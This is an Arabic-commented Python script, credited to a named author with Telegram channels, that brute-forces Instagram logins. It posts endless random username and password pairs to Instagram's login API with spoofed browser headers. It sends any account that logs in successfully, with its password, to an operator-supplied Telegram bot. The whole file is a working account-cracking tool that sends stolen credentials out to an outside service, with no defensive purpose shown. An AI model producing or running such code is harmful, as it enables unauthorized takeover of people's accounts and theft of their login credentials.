#BY : @XRR60  [ YUSEF ALI ]










































import requests,random,time,os
from user_agent import generate_user_agent as yusef
ti = str(time.time()).split('.')[0]
hits = 0
bad  = 0
R = '\033[1;31m' # أحمر
X = '\033[1;33m' # أصفر
F = '\033[2;32m' # أخضر
C = "\033[1;97m" # أبيض
B = '\033[2;36m' # سمائي
Y = '\033[1;34m' # أزرق فاتح
E = '\033[1;31m' # أحمر
B = '\033[2;36m' # سمائي
G = '\033[1;32m' # أخضر
S = '\033[1;33m' # أصفر
Z = '\033[1;31m' # أحمر
F = '\033[2;32m' # أخضر

a1 = '\x1b[1;31m' # أحمر
a2 = '\x1b[1;34m' # أزرق
a3 = '\x1b[1;32m' # أخضر
a4 = '\x1b[1;33m' # أصفر
a5 = '\x1b[38;5;208m' # برتقالي
a6 = '\x1b[38;5;5m' # أرجواني
a7 = '\x1b[38;5;13m' # وردي
a8 = '\x1b[1;30m' # أسود
a9 = '\x1b[1;37m' # أبيض
a10 = '\x1b[38;5;52m' # بني
a11 = '\x1b[38;5;8m' # رمادي
a12 = '\x1b[38;5;220m' # ذهبي
a13 = '\x1b[38;5;7m' # فضي
a14 = '\x1b[38;5;153m' # أزرق فاتح
a15 = '\x1b[38;5;18m' # أزرق داكن
a16 = '\x1b[38;5;48m' # أخضر فاتح
a17 = '\x1b[38;5;22m' # أخضر داكن
a18 = '\x1b[38;5;196m' # أحمر فاتح
a19 = '\x1b[38;5;88m' # أحمر داكن
a20 = '\x1b[38;5;226m' # أصفر فاتح
a21 = '\x1b[38;5;136m' # أصفر داكن
a22 = '\x1b[38;5;216m' # برتقالي فاتح
a23 = '\x1b[38;5;166m' # برتقالي داكن
a24 = '\x1b[38;5;234m' # أرجواني فاتح
a25 = '\x1b[38;5;91m' # أرجواني داكن
a26 = '\x1b[38;5;205m' # وردي فاتح
a27 = '\x1b[38;5;161m' # وردي داكن
a28 = '\x1b[38;5;236m' # أسود فاتح
a29 = '\x1b[38;5;233m' # أسود داكن
a30 = '\x1b[38;5;255m' # أبيض فاتح
a31 = '\x1b[38;5;231m' # أبيض داكن
a32 = '\x1b[38;5;180m' # بني فاتح
a33 = '\x1b[38;5;94m' # بني داكن
a34 = '\x1b[38;5;252m' # رمادي فاتح
a35 = '\x1b[38;5;246m' # رمادي داكن
a36 = '\x1b[38;5;228m' # ذهبي فاتح
a37 = '\x1b[38;5;172m' # ذهبي داكن
a38 = '\x1b[38;5;188m' # فضي فاتح
a39 = '\x1b[38;5;247m' # فضي داكن
a40 = '\x1b[38;5;117m' # أزرق سماوي
print('''\n\n
================================\n
Name : Yusef Ali
Porg : @XRR60 
Tele : @XRR660
Tele : @ozpzx\n
================================\n\n
''')
token =input(f"{R}[{X}⌯{R}] {X}Enter Token{R}: "+X)
print('\n')
ID =input(f"{R}[{X}⌯{R}] {X}Enter ID{R}: "+X);os.system('clear')
def ss(user, pa):
    global hits,bad
    headers = {
        'authority': 'www.instagram.com',
        'accept': '*/*',
        'accept-language': 'ar-IQ,ar-AE;q=0.9,ar;q=0.8,en-US;q=0.7,en;q=0.6',
        'content-type': 'application/x-www-form-urlencoded',
        'origin': 'https://www.instagram.com',
        'referer': 'https://www.instagram.com/accounts/login/',
        'sec-ch-prefers-color-scheme': 'light',
        'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
        'sec-ch-ua-full-version-list': '"Chromium";v="137.0.7337.0", "Not/A)Brand";v="24.0.0.0"',
        'sec-ch-ua-platform-version': '""',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': str(yusef()),
        'x-asbd-id': '359341',
        'x-csrftoken': 'K1dZ0Jk0phFTZg0enai6Gt3XQ7jpHNCi',
        'x-ig-app-id': '936619743392459',
        'x-ig-www-claim': '0',
        'x-instagram-ajax': '1026243703',
        'x-requested-with': 'XMLHttpRequest',
        'x-web-session-id': '4wudh8:8jr6n5:7wiz6m',
    }
    data = {
        'enc_password': f'#PWD_INSTAGRAM_BROWSER:0:{ti}:{pa}',
        'caaF2DebugGroup': '0',
        'isPrivacyPortalReq': 'false',
        'loginAttemptSubmissionCount': '0',
        'optIntoOneTap': 'false',
        'queryParams': '{}',
        'trustedDeviceRecords': '{}',
        'username': user,
        'jazoest': '22671',
    }
    response = requests.post('https://www.instagram.com/api/v1/web/accounts/login/ajax/', headers=headers, data=data).text
    if 'authenticated":true' in response:
        hits += 1
        os.system('clear')
        print(f'\r   {F}Hits{a22}: {F}{hits}  {X}  |   {R}False {a22}: {R}{bad}  {F}  {X}  |  {X}Chech{a22}: {X}{user}', end="")
        dif = f'''
New Account Instagram [ YUSEF ALI ]
⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯
● User : {user}

● Password : {pa}

● Url : https://www.instagram.com/{user}?igsh=dHFvYWhydThqYjh3
⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯⌯
BY : @XRR60  | Ch : @XRR660 | Ch : @ozpzx
'''
        requests.get("https://api.telegram.org/bot"+str(token)+"/sendMessage?chat_id="+str(ID)+"&text="+str(dif))
    else:
        bad +=1
        os.system('clear')
        print(f'\r   {F}Hits{a22}: {F}{hits}  {X}  |   {R}False {a22}: {R}{bad}  {F}  {X}  |  {X}Chech{a22}: {X}{user}', end="")
def p():
    while True:
        user = "".join(random.choice('qwertyuiopasdfghjklzxcvbnm1234567890') for i in range(6))
        pa = "".join(random.choice('qwertyuiopasdfghjklzxcvbnm1234567890') for i in range(8))
        ss(user, pa)
p()